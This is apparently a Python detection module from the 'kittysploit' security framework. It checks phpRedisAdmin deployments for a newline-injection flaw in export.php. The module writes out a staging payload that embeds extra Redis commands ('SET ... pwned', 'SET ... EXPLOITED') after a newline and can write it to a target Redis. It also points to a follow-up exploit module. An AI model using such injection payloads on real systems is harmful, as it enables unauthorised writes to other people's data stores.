#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-159430 — phpRedisAdmin panel + export.php injection surface detection."""

from __future__ import annotations

import secrets

import redis

from kittysploit import *
from lib.protocols.http.http_client import Http_client
from lib.protocols.tcp.tcp_scanner_client import Tcp_scanner_client
from lib.protocols.http.phpredisadmin import Phpredisadmin


class Module(Scanner, Http_client, Tcp_scanner_client, Phpredisadmin):
    CVE_ID = "CVE-2026-159430"
    _KEY_PREFIX = "kittysploit:cve-2026-159430"

    __info__ = {
        "name": "phpRedisAdmin Export Injection Detection (CVE-2026-159430)",
        "description": (
            "Detects phpRedisAdmin and CVE-2026-159430 exposure: fingerprints the panel, "
            "optionally stages a newline payload on Redis when redis_port is set, simulates "
            "export.php addslashes behavior, and can fetch export.php with HTTP credentials "
            "to find embedded newlines inside quoted values."
        ),
        "author": ["KittySploit Team"],
        "severity": "high",
        "cve": [CVE_ID],
        "references": [
            "https://nvd.nist.gov/vuln/detail/CVE-2026-159430",
            "https://github.com/ErikDubbelboer/phpRedisAdmin/pull/239",
        ],
        "tags": [
            "web",
            "scanner",
            "redis",
            "phpredisadmin",
            "command-injection",
            "cve-2026-159430",
        ],
        "agent": {
            "risk": "active",
            "effects": ["network_probe"],
            "expected_requests": 3,
            "reversible": True,
            "approval_required": False,
            "produces": ["tech_hints", "risk_signals", "endpoints"],
            "chain": {
                "suggested_followups": [
                    "exploits/linux/redis/phpredisadmin_cve_2026_159430_export_inject",
                    "scanner/redis/redis_unauth_write_detect",
                ],
            },
        },
    }

    port = OptPort(443, "HTTP(S) port for phpRedisAdmin", True)
    redis_port = OptPort(0, "Redis port for optional staging probe (0 = skip)", False, advanced=True)
    redis_password = OptString("", "Redis AUTH password for staging probe", False, advanced=True)
    redis_db = OptInteger(0, "Redis DB for staging probe", False, advanced=True)
    export_path = OptString("", "export.php path (empty = auto)", False)
    http_auth = OptString("", "HTTP Basic auth (user:pass)", False, advanced=True)
    http_cookie = OptString("", "Cookie for export.php", False, advanced=True)
    stage_payload = OptBool(
        False,
        "Write a short-lived staging key on Redis (requires redis_port)",
        False,
        advanced=True,
    )

    @staticmethod
    def _staging_value(payload_key: str, injected_key: str, marker_key: str) -> str:
        return (
            "normal_value\n"
            f"SET {injected_key} pwned\n"
            f"SET {marker_key} EXPLOITED"
        )

    @classmethod
    def _staging_keys(cls, run_id: str) -> tuple[str, str, str]:
        base = f"{cls._KEY_PREFIX}:{run_id}"
        return (
            f"{base}:payload",
            f"{base}:injected",
            f"{base}:marker",
        )

    def _redis_stage_check(self) -> dict:
        rport = int(self.redis_port or 0)
        if rport <= 0:
            return {}
        host = self._host()
        if not host:
            return {}
        run_id = secrets.token_hex(4)
        payload_key, injected_key, marker_key = self._staging_keys(run_id)
        value = self._staging_value(payload_key, injected_key, marker_key)
        export_text = self.simulate_export({payload_key: value})
        result = {
            "redis_reachable": False,
            "redis_writable": False,
            "simulated_split": self.export_splits_commands(export_text),
            "replay_lines": len(self.replay_commands(export_text)),
        }
        password = str(self.redis_password or "").strip() or None
        conn = redis.Redis(
            host=host,
            port=rport,
            password=password,
            db=int(self.redis_db or 0),
            decode_responses=True,
            socket_timeout=min(float(self._timeout()), 5.0),
            socket_connect_timeout=min(float(self._timeout()), 5.0),
        )
        try:
            conn.ping()
            result["redis_reachable"] = True
        except redis.RedisError:
            return result

        if not bool(self.stage_payload):
            return result

        try:
            conn.set(payload_key, value, ex=120)
            result["redis_writable"] = True
            conn.delete(payload_key, injected_key, marker_key)
        except redis.RedisError:
            return result
        return result

    def run(self):
        panel_ok, panel_path = self.phpredisadmin_panel_detect()
        export_hits: list[str] = []
        quoted_newline = False

        for path in self.phpredisadmin_export_paths():
            status, body = self.phpredisadmin_fetch_export(path)
            if status in (200, 401, 403):
                export_hits.append(f"{path} (HTTP {status})")
            if status == 200 and body:
                if self.export_has_quoted_newline(body):
                    quoted_newline = True
                elif self.export_splits_commands(body):
                    quoted_newline = True

        redis_info = self._redis_stage_check()
        simulated = bool(redis_info.get("simulated_split"))

        if not panel_ok and not export_hits and not redis_info.get("redis_reachable"):
            return False

        reasons: list[str] = []
        if panel_ok:
            reasons.append(f"phpRedisAdmin panel at {panel_path}")
        if export_hits:
            reasons.append("export.php reachable: " + ", ".join(export_hits))
        if quoted_newline:
            reasons.append("export dump contains newline inside quoted value")
        elif simulated:
            reasons.append(
                "staging simulation splits into "
                f"{redis_info.get('replay_lines', 0)} redis-cli commands"
            )
        if redis_info.get("redis_writable"):
            reasons.append("Redis accepted short-lived staging key")

        severity = "high" if quoted_newline or simulated else "info"
        if quoted_newline:
            severity = "critical"

        self.set_info(
            severity=severity,
            cve=self.CVE_ID,
            reason="; ".join(reasons) or "phpRedisAdmin-related surface observed",
            panel=panel_ok,
            confidence="high" if quoted_newline else "medium",
            **{k: v for k, v in redis_info.items() if v},
        )
        return panel_ok or bool(export_hits) or bool(redis_info.get("redis_reachable"))